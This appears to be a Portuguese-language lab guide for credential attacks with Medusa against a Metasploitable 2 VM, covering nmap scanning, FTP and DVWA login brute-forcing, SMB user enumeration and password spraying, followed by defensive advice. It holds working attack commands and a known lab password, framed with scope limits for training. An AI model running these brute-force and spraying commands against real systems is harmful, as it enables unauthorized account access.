# Roteiro técnico do laboratório

Faça estes passos apenas na VM Metasploitable 2 do seu laboratório Host-Only. Não reutilize os comandos contra outro alvo.

## 1. Conferir ferramentas e módulos

No Kali, confira a versão e os módulos presentes. O segundo comando mostra opções específicas do módulo FTP; o terceiro verifica se o módulo de formulário Web está instalado e quais campos ele espera.

```bash
medusa -V
medusa -M ftp -q
medusa -M web-form -q
```

Se `web-form` não aparecer ou a sintaxe exibida divergir deste guia, não execute o cenário web até adaptar os parâmetros à versão instalada.

## 2. Descobrir os serviços do alvo

Substitua o IP de exemplo pelo endereço da VM Metasploitable 2 na rede Host-Only. O escaneamento verifica somente as portas necessárias ao roteiro.

```bash
TARGET=192.168.56.101
nmap -n -sV -p 21,80,139,445 "$TARGET" -oN evidencia-nmap.txt
```

Confirme que o IP pertence à VM vulnerável antes de continuar. Se uma porta estiver fechada, confira primeiro a rede e o serviço dentro da VM; não amplie a varredura para outras redes.

## 3. FTP — lista curta de credenciais

O repositório fornece pequenas listas em `wordlists/`. Este exemplo testa as combinações da lista no FTP do alvo, com uma tentativa simultânea e encerra ao encontrar uma combinação válida. O resultado é gravado em `evidencia-ftp.txt`.

```bash
medusa -h "$TARGET" \
  -U wordlists/users.txt \
  -P wordlists/passwords.txt \
  -M ftp -t 1 -f \
  -O evidencia-ftp.txt
```

Uma mensagem de credencial válida é um indício que deve ser confirmado manualmente. Para validar, conecte-se ao endereço do alvo com um cliente FTP interativo e forneça a credencial no prompt; não coloque a senha diretamente na linha de comando.

## 4. DVWA — formulário Web

Primeiro abra o endereço do DVWA no navegador do Kali e confirme o caminho da página de login, o nível de segurança e o texto exibido em caso de falha. No Metasploitable 2, o caminho costuma ser `http://<IP>/dvwa/login.php`, mas confirme no seu ambiente.

O exemplo abaixo usa o módulo `web-form` e uma lista curta de senhas para o usuário de demonstração do DVWA. `DENY-SIGNAL` deve ser uma frase que aparece na resposta de falha; sem isso, o módulo pode classificar resultados incorretamente. `FORM-DATA` precisa corresponder aos nomes e à ordem dos campos observados no formulário.

```bash
medusa -h "$TARGET" \
  -u admin \
  -P wordlists/passwords.txt \
  -M web-form \
  -m FORM:"/dvwa/login.php" \
  -m DENY-SIGNAL:"Login failed" \
  -m FORM-DATA:"post?username=&password=&Login=Login" \
  -t 1 -f \
  -O evidencia-dvwa.txt
```

O Medusa não lida necessariamente com todos os fluxos Web. Tokens CSRF, cookies de sessão, controles de segurança do DVWA e redirecionamentos podem invalidar o teste ou produzir falsos resultados. Se o login legítimo no navegador funciona, mas o módulo não acompanha o fluxo, registre a limitação no relatório em vez de tentar contornar os controles.

## 5. SMB — enumeração e password spraying

Faça enumeração somente contra o alvo do laboratório. `enum4linux -U` tenta listar usuários SMB/RPC que o servidor permite divulgar; essa enumeração pode ser bloqueada pela configuração do serviço.

```bash
enum4linux -U "$TARGET" | tee evidencia-enumeracao-smb.txt
```

Revise a saída e mantenha em `wordlists/users.txt` apenas contas de teste pertinentes ao alvo. O comando abaixo testa uma única senha de laboratório contra essa lista, usando uma thread, e guarda a saída.

```bash
medusa -h "$TARGET" \
  -U wordlists/users.txt \
  -p msfadmin \
  -M smbnt -t 1 \
  -O evidencia-smb.txt
```

Não aumente o volume de tentativas para compensar uma enumeração sem resultado. Para validar uma credencial identificada, use `smbclient` interativamente; ele solicitará a senha:

```bash
smbclient -L "//$TARGET" -U msfadmin
```

## 6. Registrar resultados

Preencha [`relatorio-laboratorio.md`](./relatorio-laboratorio.md) com data, versões, topologia, IP privado usado, comandos executados, resultados observados e limitações. Guarde as saídas dos comandos e capturas de tela sem expor credenciais fora do laboratório. Não declare acesso bem-sucedido sem validação manual.

## 7. Interpretação defensiva

- Muitas falhas seguidas podem ser detectadas por logs do serviço e alertas de monitoramento.
- Rate limiting, atraso progressivo e políticas de bloqueio reduzem tentativas automatizadas; configure bloqueios para evitar impacto por lockout.
- Contas exclusivas, senhas fortes e MFA reduzem o efeito de credenciais fracas/reutilizadas.
- Remova FTP sem criptografia e SMB desnecessário; restrinja o acesso por firewall e mantenha os serviços atualizados.
- Em produção, investigue a origem e o escopo dos eventos antes de bloquear contas ou hosts.
